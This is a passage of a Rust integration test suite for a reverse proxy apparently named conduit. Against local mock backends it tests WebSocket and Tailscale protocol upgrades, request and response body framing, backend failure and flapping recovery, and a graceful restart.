    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let heads: Heads = Arc::default();
    let h = heads.clone();
    thread::spawn(move || {
        for mut stream in listener.incoming().flatten() {
            let heads = h.clone();
            thread::spawn(move || {
                let head = read_head(&mut stream);
                if head.is_empty() {
                    return;
                }
                heads.lock().unwrap().push(head.clone());
                let upgrade = head_value(&head, "upgrade");
                if upgrade.is_none() || head.starts_with("POST /decline ") {
                    let len = head_value(&head, "content-length").map_or(0, |v| v.parse().unwrap());
                    let mut body = vec![0; len];
                    if stream.read_exact(&mut body).is_ok() {
                        let _ = stream.write_all(
                            b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\nplain",
                        );
                    }
                    return;
                }
                let _ = write!(
                    stream,
                    "HTTP/1.1 101 Switching Protocols\r\nUpgrade: {}\r\nConnection: Upgrade\r\n\r\n",
                    upgrade.unwrap()
                );
                let mut buf = [0u8; 8192];
                while let Ok(n @ 1..) = stream.read(&mut buf) {
                    if stream.write_all(&buf[..n]).is_err() {
                        return;
                    }
                }
            });
        }
    });
    (port, heads)
}

/// Sends `request` and reads the response head, leaving the stream at the upgraded bytes.
fn open_upgrade(port: u16, request: &str) -> (TcpStream, String) {
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(request.as_bytes()).unwrap();
    let head = read_head(&mut s);
    (s, head)
}

fn websocket_request(host: &str) -> String {
    format!(
        "GET /socket HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\
         Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n"
    )
}

/// What a Tailscale client sends to headscale: not a WebSocket.
fn tailscale_request(host: &str) -> String {
    format!(
        "POST /ts2021 HTTP/1.1\r\nHost: {host}\r\nUpgrade: tailscale-control-protocol\r\n\
         Connection: upgrade\r\nX-Tailscale-Handshake: AAAA\r\nKeep-Alive: timeout=5\r\n\
         TE: trailers\r\nContent-Length: 0\r\n\r\n"
    )
}

fn echo(s: &mut TcpStream, data: &[u8]) {
    s.write_all(data).unwrap();
    let mut back = vec![0; data.len()];
    s.read_exact(&mut back).unwrap();
    assert_eq!(back, data);
}

/// Seconds until the proxy closes a connection on which nobody sends anything.
fn idle_close(s: &mut TcpStream) -> Duration {
    let start = Instant::now();
    let mut b = [0u8; 1];
    let n = s.read(&mut b).unwrap_or(0);
    assert_eq!(n, 0, "data on an idle connection");
    start.elapsed()
}

#[test]
fn protocol_upgrades() {
    let dir = test_dir("upgrade-proto");
    let (up, heads) = upgrade_upstream();
    let (http_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    let cfg = format!(
        r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
sites:
  - id: ws
    hosts: [ws.test]
    upstream: http://127.0.0.1:{up}
    max_body_size: 1k
    read_timeout: 2s
  - id: any
    hosts: [any.test]
    upstream: http://127.0.0.1:{up}
    upgrade: any
    upgrade_idle_timeout: 2s
    max_body_size: 1k
  - id: off
    hosts: [off.test]
    upstream: http://127.0.0.1:{up}
    upgrade: off
  - id: cached
    hosts: [cache.test]
    upstream: http://127.0.0.1:{up}
    cache: true
"#,
        d = dir.display()
    );
    std::fs::write(&cfg_path, &cfg).unwrap();
    let proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let last_head = || heads.lock().unwrap().last().cloned().unwrap();

    // WebSocket (the default mode): switched, and the stream is not a request body, so far
    // more than max_body_size (1k) flows both ways.
    let (mut s, head) = open_upgrade(http_port, &websocket_request("ws.test"));
    assert!(head.starts_with("HTTP/1.1 101"), "{head}");
    let up_head = last_head();
    assert_eq!(
        head_value(&up_head, "upgrade").as_deref(),
        Some("websocket")
    );
    assert!(
        head_value(&up_head, "sec-websocket-key").is_some(),
        "{up_head}"
    );
    for i in 0..8u8 {
        echo(&mut s, &[b'a' + i; 1024]);
    }
    drop(s);

    // The default mode passes WebSockets only: Tailscale's upgrade arrives as a plain request.
    let (_s, head) = open_upgrade(http_port, &tailscale_request("ws.test"));
    assert!(head.starts_with("HTTP/1.1 200"), "{head}");
    assert_eq!(head_value(&last_head(), "upgrade"), None);

    // `upgrade: any` (headscale): the handshake reaches the upstream intact, minus the
    // hop-by-hop headers no handshake needs, and the connection switches.
    let (mut s, head) = open_upgrade(http_port, &tailscale_request("any.test"));
    assert!(head.starts_with("HTTP/1.1 101"), "{head}");
    let up_head = last_head();
    assert!(up_head.starts_with("POST /ts2021 "), "{up_head}");
    assert_eq!(
        head_value(&up_head, "upgrade").as_deref(),
        Some("tailscale-control-protocol")
    );
    assert_eq!(
        head_value(&up_head, "connection").as_deref(),
        Some("upgrade")
    );
    assert_eq!(
        head_value(&up_head, "x-tailscale-handshake").as_deref(),
        Some("AAAA")
    );
    assert_eq!(head_value(&up_head, "keep-alive"), None, "{up_head}");
    assert_eq!(head_value(&up_head, "te"), None, "{up_head}");
    echo(&mut s, &[7; 4096]);
    drop(s);

    // `upgrade: off`: even a WebSocket handshake stays an ordinary request.
    let (_s, head) = open_upgrade(http_port, &websocket_request("off.test"));
    assert!(head.starts_with("HTTP/1.1 200"), "{head}");
    assert_eq!(head_value(&last_head(), "upgrade"), None);

    // An Upgrade header alone does not lift max_body_size: only a completed switch does.
    let body = "x".repeat(4096);
    let (_s, head) = open_upgrade(
        http_port,
        &format!(
            "POST /decline HTTP/1.1\r\nHost: any.test\r\nUpgrade: foo\r\nConnection: upgrade\r\n\
             Content-Length: {}\r\n\r\n{body}",
            body.len()
        ),
    );
    assert!(head.starts_with("HTTP/1.1 413"), "{head}");

    // Idle limit: upgrade_idle_timeout, or the site's read_timeout when unset.
    for (host, request) in [
        ("any.test", tailscale_request("any.test")),
        ("ws.test", websocket_request("ws.test")),
    ] {
        let (mut s, head) = open_upgrade(http_port, &request);
        assert!(head.starts_with("HTTP/1.1 101"), "{host}: {head}");
        let idle = idle_close(&mut s);
        assert!(
            idle >= Duration::from_millis(1500) && idle < Duration::from_secs(6),
            "{host}: closed after {idle:?}, expected ~2s"
        );
    }
    // Traffic in either direction keeps it open past the limit.
    let (mut s, _) = open_upgrade(http_port, &websocket_request("ws.test"));
    for _ in 0..7 {
        thread::sleep(Duration::from_millis(500));
        echo(&mut s, b"ping");
    }
    drop(s);

    // A cache-enabled site never caches an upgrade, and a reload leaves open upgraded
    // connections alone.
    let (mut s, head) = open_upgrade(http_port, &websocket_request("cache.test"));
    assert!(head.starts_with("HTTP/1.1 101"), "{head}");
    echo(&mut s, b"before reload");
    let extra =
        format!("  - id: new\n    hosts: [new.test]\n    upstream: http://127.0.0.1:{up}\n");
    std::fs::write(&cfg_path, cfg.clone() + &extra).unwrap();
    signal(proxy.child.id(), "-HUP");
    wait_until(
        "reload picks up the new site",
        Duration::from_secs(10),
        || http(http_port, "new.test", "/", &[]).status == 200,
    );
    echo(&mut s, b"after reload");
    drop(s);

    // One access log line per upgraded connection, written when it ends, with the bytes the
    // client sent through it and no error (a stream cut by the body limit logs one).
    wait_until(
        "access log of the upgraded connections",
        Duration::from_secs(5),
        || {
            let log = std::fs::read_to_string(dir.join("access.log")).unwrap_or_default();
            log.lines().any(|l| {
                l.contains("\"host\":\"ws.test\"")
                    && l.contains("\"status\":101")
                    && l.contains("\"bytes_received\":8192")
                    && !l.contains("\"error\"")
            })
        },
    );
}

/// Bytes that look like nothing in particular, CR and LF included.
fn noise(len: usize, seed: u64) -> Vec<u8> {
    let mut x = seed | 1;
    (0..len)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            x as u8
        })
        .collect()
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

/// An upstream that answers a request body (Content-Length or chunked) with its length and
/// SHA-256, and `GET /stream/<n>` with n bytes. Under `/slow` it reads bodies 4 KiB at a time
/// with a pause after each piece, so the proxy has to hold the client back.
fn body_upstream() -> u16 {
    fn read_n(r: &mut impl BufRead, mut left: usize, slow: bool, out: &mut Vec<u8>) -> Option<()> {
        while left > 0 {
            let take = if slow { left.min(4096) } else { left };
            let start = out.len();
            out.resize(start + take, 0);
            r.read_exact(&mut out[start..]).ok()?;
            left -= take;
            if slow {
                thread::sleep(Duration::from_millis(1));
            }
        }
        Some(())
    }
    fn serve(stream: TcpStream) -> Option<()> {
        let mut r = BufReader::new(stream.try_clone().ok()?);
        let mut w = stream;
        loop {
            let mut head = Vec::new();
            loop {
                let mut line = String::new();
                if r.read_line(&mut line).ok()? == 0 {
                    return None;
                }
                if line == "\r\n" {
                    break;
                }
                head.push(line.to_ascii_lowercase());
            }
            let target = head[0].split_whitespace().nth(1)?.to_string();
            let slow = target.starts_with("/slow");
            let header = |name: &str| {
                head.iter()
                    .find_map(|l| l.strip_prefix(name).map(|v| v.trim().to_string()))
            };
            let mut body = Vec::new();
            if header("transfer-encoding:").as_deref() == Some("chunked") {
                loop {
                    let mut line = String::new();
                    r.read_line(&mut line).ok()?;
                    let size = usize::from_str_radix(line.trim().split(';').next()?, 16).ok()?;
                    if size == 0 {
                        while r.read_line(&mut line).ok()? > 0 && !line.ends_with("\r\n\r\n") {
                            if line == "0\r\n\r\n" || line.trim().is_empty() {
                                break;
                            }
                        }
                        break;
                    }
                    read_n(&mut r, size, slow, &mut body)?;
                    r.read_line(&mut String::new()).ok()?;
                }
            } else if let Some(len) = header("content-length:") {
                read_n(&mut r, len.parse().ok()?, slow, &mut body)?;
            }
            if let Some(n) = target.strip_prefix("/stream/") {
                let n: usize = n.parse().ok()?;
                w.write_all(format!("HTTP/1.1 200 OK\r\nContent-Length: {n}\r\n\r\n").as_bytes())
                    .ok()?;
                let chunk = noise(65536, 7);
                let mut left = n;
                while left > 0 {
                    let take = left.min(chunk.len());
                    w.write_all(&chunk[..take]).ok()?;
                    left -= take;
                }
            } else {
                let reply = format!("{} {}", body.len(), hex(&openssl::sha::sha256(&body)));
                w.write_all(
                    format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{reply}",
                        reply.len()
                    )
                    .as_bytes(),
                )
                .ok()?;
            }
        }
    }
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            thread::spawn(move || serve(stream));
        }
    });
    port
}

/// One request on a kept-alive connection; the response status and body.
fn body_exchange(
    r: &mut BufReader<TcpStream>,
    method: &str,
    path: &str,
    body: &[u8],
    chunked: bool,
) -> (u16, Vec<u8>) {
    let mut w = r.get_ref().try_clone().unwrap();
    let framing = if chunked {
        "Transfer-Encoding: chunked".to_string()
    } else {
        format!("Content-Length: {}", body.len())
    };
    w.write_all(
        format!("{method} {path} HTTP/1.1\r\nHost: body.test\r\n{framing}\r\n\r\n").as_bytes(),
    )
    .unwrap();
    if chunked {
        // Uneven chunks, so they straddle the proxy's reads.
        let mut rest = body;
        let mut size = 1;
        while !rest.is_empty() {
            let take = size.min(rest.len());
            w.write_all(format!("{take:x}\r\n").as_bytes()).unwrap();
            w.write_all(&rest[..take]).unwrap();
            w.write_all(b"\r\n").unwrap();
            rest = &rest[take..];
            size = size * 7 % 9001 + 1;
        }
        w.write_all(b"0\r\n\r\n").unwrap();
    } else {
        w.write_all(body).unwrap();
    }
    let mut status = String::new();
    r.read_line(&mut status).unwrap();
    let mut len = 0;
    loop {
        let mut line = String::new();
        r.read_line(&mut line).unwrap();
        if line == "\r\n" {
            break;
        }
        if let Some(v) = line.to_ascii_lowercase().strip_prefix("content-length:") {
            len = v.trim().parse().unwrap();
        }
    }
    let mut resp = vec![0; len];
    r.read_exact(&mut resp).unwrap();
    let code = status.split_whitespace().nth(1).unwrap().parse().unwrap();
    (code, resp)
}

/// Request bodies of every size and framing, fast and slow upstream reads, uploads in parallel
/// and a large response, all through the task pipes between the proxy's two halves.
#[test]
fn request_and_response_bodies() {
    let dir = test_dir("bodies");
    let upstream = body_upstream();
    let http_port = free_port();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
access_log:
  path: {d}/access.log
sites:
  - id: bodies
    hosts: [body.test]
    upstream: http://127.0.0.1:{upstream}
    max_body_size: 16m
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let connect = move || {
        let s = TcpStream::connect(("127.0.0.1", http_port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(20))).unwrap();
        BufReader::new(s)
    };
    let want = |body: &[u8]| format!("{} {}", body.len(), hex(&openssl::sha::sha256(body)));

    // One connection, kept alive across every request.
    let mut conn = connect();
    for (i, size) in [0, 1, 65_536, 3_000_000].into_iter().enumerate() {
        let body = noise(size, i as u64 + 1);
        for path in ["/fast", "/slow"] {
            if path == "/slow" && size > 1_000_000 {
                continue;
            }
            for chunked in [false, true] {
                let (status, resp) = body_exchange(&mut conn, "POST", path, &body, chunked);
                assert_eq!(status, 200, "{size} bytes to {path}, chunked {chunked}");
                assert_eq!(
                    String::from_utf8_lossy(&resp),
                    want(&body),
                    "{size} bytes to {path}, chunked {chunked}"
                );
            }
        }
    }
    // A slow upstream and a body far larger than the pipes and socket buffers hold.
    let body = noise(1_000_000, 9);
    let (status, resp) = body_exchange(&mut conn, "PUT", "/slow/put", &body, true);
    assert_eq!(
        (status, String::from_utf8_lossy(&resp).into_owned()),
        (200, want(&body))
    );

    // Uploads in parallel, three per connection.
    let uploads: Vec<_> = (0..8)
        .map(|t| {
            thread::spawn(move || {
                let mut conn = connect();
                for k in 0..3 {
                    let body = noise(200_000 + t * 1000 + k, (t * 10 + k) as u64);
                    let (status, resp) =
                        body_exchange(&mut conn, "POST", "/fast", &body, k % 2 == 1);
                    assert_eq!(status, 200);
                    assert_eq!(String::from_utf8_lossy(&resp), want(&body));
                }
            })
        })
        .collect();
    for u in uploads {
        u.join().unwrap();
    }

    // A response much larger than the pipe, read to the end.
    let (status, resp) = body_exchange(&mut conn, "GET", "/stream/20000000", b"", false);
    assert_eq!(status, 200);
    assert_eq!(resp.len(), 20_000_000);
    assert!(resp.chunks(65536).all(|c| c == &noise(65536, 7)[..c.len()]));
}

/// [`Flappy`] state: answering.
const UP: u8 = 0;
/// Port closed (connecting is refused) and every open connection shut down, as when the
/// backend process dies.
const DOWN: u8 = 1;
/// Requests are read but never answered, as when the backend is stuck.
const HANG: u8 = 2;

/// Keep-alive backend that the test switches between [`UP`], [`DOWN`] and [`HANG`] while
/// traffic runs. It answers with the request body, the path in `X-Path` and its port in
/// `X-Backend`.
struct Flappy {
    port: u16,
    mode: Arc<AtomicU8>,
    /// The mode the listener thread has put into effect.
    applied: Arc<AtomicU8>,
}

impl Flappy {
    fn start() -> Flappy {
        let port = free_port();
        let mode = Arc::new(AtomicU8::new(UP));
        let applied = Arc::new(AtomicU8::new(u8::MAX));
        let (m, a) = (mode.clone(), applied.clone());
        thread::spawn(move || {
            let conns = Arc::new(Mutex::new(Vec::<TcpStream>::new()));
            let mut listener: Option<TcpListener> = None;
            loop {
                let want = m.load(Ordering::SeqCst);
                if want == DOWN {
                    if listener.take().is_some() {
                        for c in conns.lock().unwrap().drain(..) {
                            let _ = c.shutdown(std::net::Shutdown::Both);
                        }
                    }
                    a.store(DOWN, Ordering::SeqCst);
                    thread::sleep(Duration::from_millis(1));
                    continue;
                }
                if listener.is_none() {
                    match TcpListener::bind(("127.0.0.1", port)) {
                        Ok(l) => {
                            l.set_nonblocking(true).unwrap();
                            listener = Some(l);
                        }
                        Err(_) => {
                            thread::sleep(Duration::from_millis(1));
                            continue;
                        }
                    }
                }
                a.store(want, Ordering::SeqCst);
                match listener.as_ref().unwrap().accept() {
                    Ok((s, _)) => {
                        s.set_nonblocking(false).unwrap();
                        conns.lock().unwrap().push(s.try_clone().unwrap());
                        let m = m.clone();
                        thread::spawn(move || serve_flappy(s, port, &m));
                    }
                    Err(_) => thread::sleep(Duration::from_millis(1)),
                }
            }
        });
        let f = Flappy {
            port,
            mode,
            applied,
        };
        f.set(UP);
        f
    }

    /// Switches the mode and returns once it is in effect.
    fn set(&self, mode: u8) {
        self.mode.store(mode, Ordering::SeqCst);
        let deadline = Instant::now() + Duration::from_secs(5);
        while self.applied.load(Ordering::SeqCst) != mode {
            assert!(
                Instant::now() < deadline,
                "backend {} did not switch",
                self.port
            );
            thread::sleep(Duration::from_micros(200));
        }
    }
}

fn serve_flappy(stream: TcpStream, port: u16, mode: &AtomicU8) {
    let mut reader = BufReader::new(stream.try_clone().unwrap());
    let mut stream = stream;
    loop {
        let mut head = String::new();
        loop {
            let mut line = String::new();
            if reader.read_line(&mut line).unwrap_or(0) == 0 {
                return;
            }
            if line == "\r\n" {
                break;
            }
            head.push_str(&line);
        }
        let path = head.split(' ').nth(1).unwrap_or("").to_string();
        let len = head
            .lines()
            .find_map(|l| {
                l.to_ascii_lowercase()
                    .strip_prefix("content-length:")
                    .map(|v| v.trim().parse().unwrap_or(0))
            })
            .unwrap_or(0usize);
        let mut body = vec![0; len];
        if reader.read_exact(&mut body).is_err() {
            return;
        }
        while mode.load(Ordering::SeqCst) == HANG {
            thread::sleep(Duration::from_millis(5));
        }
        if mode.load(Ordering::SeqCst) == DOWN {
            return;
        }
        let mut resp = format!(
            "HTTP/1.1 200 OK\r\nX-Backend: {port}\r\nX-Path: {path}\r\nContent-Length: {}\r\n\r\n",
            body.len()
        )
        .into_bytes();
        resp.extend_from_slice(&body);
        if stream.write_all(&resp).is_err() {
            return;
        }
    }
}

/// One request of the flapping test; times in microseconds since the test began.
struct Rec {
    start: u64,
    end: u64,
    /// 0: no answer.
    status: u16,
    backend: u16,
    kind: u8,
}

struct Answer {
    status: u16,
    backend: u16,
    path: String,
    body: Vec<u8>,
    close: bool,
}

/// Sends one request and reads its answer (`Content-Length` or chunked).
fn keepalive_exchange(conn: &mut BufReader<TcpStream>, req: &[u8]) -> Result<Answer, String> {
    conn.get_mut()
        .write_all(req)
        .map_err(|e| format!("write: {e}"))?;
    let mut line = String::new();
    match conn.read_line(&mut line) {
        Ok(0) => return Err("closed before answering".into()),
        Ok(_) => {}
        Err(e) => return Err(format!("read: {e}")),
    }
    let status = line
        .split(' ')
        .nth(1)
        .and_then(|s| s.parse().ok())
        .ok_or_else(|| format!("bad status line {line:?}"))?;
    let (mut len, mut chunked, mut close, mut backend, mut path) =
        (0, false, false, 0, String::new());
    loop {
        line.clear();
        conn.read_line(&mut line)
            .map_err(|e| format!("head: {e}"))?;
        if line == "\r\n" || line.is_empty() {
            break;
        }
        let (k, v) = line.split_once(':').unwrap_or((&line, ""));
        let v = v.trim();
        match k.to_ascii_lowercase().as_str() {
            "content-length" => len = v.parse().unwrap_or(0),
            "transfer-encoding" => chunked = v.eq_ignore_ascii_case("chunked"),
            "connection" => close = v.eq_ignore_ascii_case("close"),
            "x-backend" => backend = v.parse().unwrap_or(0),
            "x-path" => path = v.to_string(),
            _ => {}
        }
    }
    let mut body = Vec::new();
    if chunked {
        loop {
            line.clear();
            conn.read_line(&mut line)
                .map_err(|e| format!("chunk: {e}"))?;
            let n = usize::from_str_radix(line.trim(), 16).map_err(|_| "bad chunk size")?;
            let mut chunk = vec![0; n + 2];
            conn.read_exact(&mut chunk)
                .map_err(|e| format!("chunk: {e}"))?;
            if n == 0 {
                break;
            }
            body.extend_from_slice(&chunk[..n]);
        }
    } else {
        body.resize(len, 0);
        conn.read_exact(&mut body)
            .map_err(|e| format!("body: {e}"))?;
    }
    Ok(Answer {
        status,
        backend,
        path,
        body,
        close,
    })
}

/// Client loop of the flapping test. `kind`: bit 0 POST (else GET), bit 1 a new connection
/// per request (else keep-alive). Returns its requests and every answer that did not match
/// its request.
fn flap_client(
    port: u16,
    kind: u8,
    id: usize,
    t0: Instant,
    stop: Arc<AtomicBool>,
) -> (Vec<Rec>, Vec<String>) {
    let (post, fresh) = (kind & 1 != 0, kind & 2 != 0);
    let (mut recs, mut bad) = (Vec::new(), Vec::new());
    let mut conn: Option<BufReader<TcpStream>> = None;
    let mut seq = 0;
    while !stop.load(Ordering::Relaxed) {
        seq += 1;
        let path = format!("/c{id}/{seq}");
        let body = if post {
            format!("body {id} {seq}")
        } else {
            String::new()
        };
        let close = if fresh { "Connection: close\r\n" } else { "" };
        let req = if post {
            format!(
                "POST {path} HTTP/1.1\r\nHost: flap.test\r\nContent-Length: {}\r\n{close}\r\n{body}",
                body.len()
            )
        } else {
            format!("GET {path} HTTP/1.1\r\nHost: flap.test\r\n{close}\r\n")
        };
        let start = t0.elapsed().as_micros() as u64;
        let c = conn.get_or_insert_with(|| {
            let s = TcpStream::connect(("127.0.0.1", port)).expect("conduit accepts");
            s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
            s.set_nodelay(true).unwrap();
            BufReader::new(s)
        });
        let r = keepalive_exchange(c, req.as_bytes());
        let end = t0.elapsed().as_micros() as u64;
        let (status, backend) = match r {
            Ok(a) => {
                if a.status == 200 && (a.path != path || a.body != body.as_bytes()) {
                    bad.push(format!(
                        "{path}: got the answer for {} ({:?})",
                        a.path,
                        String::from_utf8_lossy(&a.body)
                    ));
                }
                // conduit may close the connection after an error answer.
                if fresh || a.close || a.status != 200 {
                    conn = None;
                }
                (a.status, a.backend)
            }
            Err(e) => {
                bad.push(format!(
                    "{path} ({}): {e}",
                    if post { "POST" } else { "GET" }
                ));
                conn = None;
                (0, 0)
            }
        };
        recs.push(Rec {
            start,
            end,
            status,
            backend,
            kind,
        });
        thread::sleep(Duration::from_millis(1));
    }
    (recs, bad)
}

fn open_fds(pid: u32) -> usize {
    std::fs::read_dir(format!("/proc/{pid}/fd")).map_or(0, |d| d.count())
}

/// Backends die, hang, all go down at once and flap quickly while GET and POST traffic runs
/// over keep-alive and fresh client connections. Every failed request must be explained by
/// one of those events; conduit must not panic, must answer every request, and must give
/// back every backend slot and connection afterwards.
#[test]
fn upstream_flapping() {
    let dir = test_dir("flap");
    let backends = [Flappy::start(), Flappy::start(), Flappy::start()];
    let (a, b, c) = (&backends[0], &backends[1], &backends[2]);
    let (http_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
defaults:
  upstream_idle_timeout: 1s
upstreams:
  flap:
    backends: [http://127.0.0.1:{pa}, http://127.0.0.1:{pb}, http://127.0.0.1:{pc}]
    retries: 2
    health_check: {{ path: /health, interval: 100ms, timeout: 100ms, rise: 2, fall: 2 }}
    passive: {{ failures: 3, eject: 2s }}
sites:
  - id: flap
    hosts: [flap.test]
    upstream: flap
    connect_timeout: 200ms
    read_timeout: 500ms
"#,
            d = dir.display(),
            pa = a.port,
            pb = b.port,
            pc = c.port,
        ),
    )
    .unwrap();
    let mut proxy = Proxy {
        child: spawn(&cfg_path, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    wait_for_port(admin);
    let pid = proxy.child.id();
    for f in &backends {
        let addr = format!("127.0.0.1:{}", f.port);
        wait_until("backends healthy", Duration::from_secs(5), || {
            backend_state(admin, "flap", &addr)["healthy"] == true
        });
    }
    let fds_before = open_fds(pid);

    let t0 = Instant::now();
    let now = || t0.elapsed().as_micros() as u64;
    let stop = Arc::new(AtomicBool::new(false));
    let clients: Vec<_> = (0..6)
        .map(|id| {
            // Keep-alive GET twice, keep-alive POST, fresh-connection GET twice and POST.
            let kind = [0, 0, 1, 2, 2, 3][id];
            let stop = stop.clone();
            thread::spawn(move || flap_client(http_port, kind, id, t0, stop))
        })
        .collect();
    let pause = |ms| thread::sleep(Duration::from_millis(ms));
    // When a backend died (requests in flight then may fail): from asking it to stop until
    // it had stopped.
    let mut kills = Vec::new();
    let mut kill = |f: &Flappy| {
        let from = now();
        f.set(DOWN);
        kills.push((from, now()));
    };

    pause(1500);
    let warm_end = now();
    kill(a);
    pause(2500);
    a.set(UP);
    pause(1500);

    let hang_start = now();
    b.set(HANG);
    pause(2500);
    b.set(UP);
    let hang_end = now();
    pause(1500);

    let all_down_from = now();
    for f in &backends {
        kill(f);
    }
    let all_down_start = now();
    pause(1500);
    let all_down_end = now();
    for f in &backends {
        f.set(UP);
    }
    let all_up = now();
    pause(1500);

    for _ in 0..20 {
        kill(a);
        pause(100);
        a.set(UP);
        pause(100);
    }
    let flap_end = now();
    pause(3000);
    let settled = now();
    pause(1000);
    stop.store(true, Ordering::SeqCst);

    let (mut recs, mut bad) = (Vec::new(), Vec::new());
    for h in clients {
        let (r, b) = h.join().unwrap();
        recs.extend(r);
        bad.extend(b);
    }
    assert!(
        proxy.child.try_wait().unwrap().is_none(),
        "conduit exited during the test"
    );

    // How long a stuck backend may keep getting requests: health checks (2 failed probes of
    // 100ms) or passive ejection (3 errors of 500ms each), with room for a busy machine.
    let detect = 2_000_000;
    let explained = |r: &Rec| {
        let in_flight_at_kill = kills
            .iter()
            .any(|&(from, to)| r.start <= to && r.end >= from);
        let during_hang = r.end >= hang_start && r.start <= hang_end.max(hang_start + detect);
        let all_down = r.start <= all_up && r.end >= all_down_from;
        match r.status {
            502 => in_flight_at_kill || all_down,
            504 => during_hang,
            _ => false,
        }
    };
    let failed: Vec<_> = recs.iter().filter(|r| r.status != 200).collect();
    let unexplained: Vec<_> = failed
        .iter()
        .filter(|r| !explained(r))
        .take(20)
        .map(|r| {
            format!(
                "kind {} status {} {}..{} ms",
                r.kind,
                r.status,
                r.start / 1000,
                r.end / 1000
            )
        })
        .collect();
    let count = |from: u64, to: u64, ok: bool| {
        recs.iter()
            .filter(|r| r.start >= from && r.start < to && (r.status == 200) == ok)
            .count()
    };
    eprintln!(
        "upstream_flapping: {} requests, {} failed ({} unexplained); warm-up {} ok; \
         hang {} failed; all down {} failed of {}",
        recs.len(),
        failed.len(),
        unexplained.len(),
        count(0, warm_end, true),
        count(hang_start, hang_end, false),
        count(all_down_start, all_down_end, false),
        count(all_down_start, all_down_end, false) + count(all_down_start, all_down_end, true),
    );
    assert!(
        bad.is_empty(),
        "wrong or missing answers: {:?}",
        &bad[..bad.len().min(20)]
    );
    assert!(
        unexplained.is_empty(),
        "unexplained failures: {unexplained:?}"
    );
    // No answer can come from a backend while all are down. A request that started just
    // before they came back may be retried onto one that is up again, so this looks at
    // requests that also ended within the window.
    let ok_while_down: Vec<_> = recs
        .iter()
        .filter(|r| r.start >= all_down_start && r.end <= all_down_end && r.status == 200)
        .collect();
    assert!(
        ok_while_down.is_empty(),
        "requests succeeded with every backend down: {:?}",
        ok_while_down
            .iter()
            .map(|r| (r.start, r.end, r.backend))
            .collect::<Vec<_>>()
    );
    let slow_while_down: Vec<_> = recs
        .iter()
        .filter(|r| r.start >= all_down_start && r.end <= all_down_end)
        .filter(|r| r.end - r.start >= 100_000)
        .map(|r| {
            format!(
                "kind {} status {} {}..{} ms",
                r.kind,
                r.status,
                r.start / 1000,
                r.end / 1000
            )
        })
        .collect();
    assert!(
        slow_while_down.is_empty(),
        "with every backend down, requests should fail at once: {slow_while_down:?}"
    );
    // Every backend is back in rotation once the flapping stops.
    for f in &backends {
        assert!(
            recs.iter()
                .any(|r| r.start >= settled && r.status == 200 && r.backend == f.port),
            "backend {} got no traffic after recovering",
            f.port
        );
    }
    assert!(flap_end < settled);

    let stderr = std::fs::read_to_string(dir.join("stderr.log")).unwrap();
    assert!(!stderr.contains("panicked"), "conduit panicked:\n{stderr}");
    // Every request is logged once, nothing stays leased, and pooled connections close.
    let lines = || std::fs::read_to_string(dir.join("access.log")).map_or(0, |s| s.lines().count());
    wait_until("every request logged", Duration::from_secs(5), || {
        lines() == recs.len()
    });
    for f in &backends {
        let addr = format!("127.0.0.1:{}", f.port);
        wait_until("backend idle and healthy", Duration::from_secs(5), || {
            let s = backend_state(admin, "flap", &addr);
            s["in_flight"] == 0 && s["healthy"] == true
        });
    }
    wait_until(
        "upstream connections closed",
        Duration::from_secs(6),
        || open_fds(pid) <= fds_before + 2,
    );
    let _ = proxy.child.kill();
}

/// A graceful upgrade with WebSockets open. After SIGQUIT the old process keeps accepting for
/// 5 s (Pingora's fixed `CLOSE_TIMEOUT`, so no connection finds nobody listening), then stops
/// accepting, waits `shutdown_grace`, and gives its runtimes `shutdown_timeout`. Its
/// WebSockets keep flowing until then and are closed when it exits (clients reconnect);
/// it does not linger.
#[test]
fn upgrade_with_open_websockets() {
    let dir = test_dir("upgrade-ws");
    let (up, _) = upgrade_upstream();
    let (http_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 2s
  shutdown_timeout: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
sites:
  - id: ws
    hosts: [ws.test]
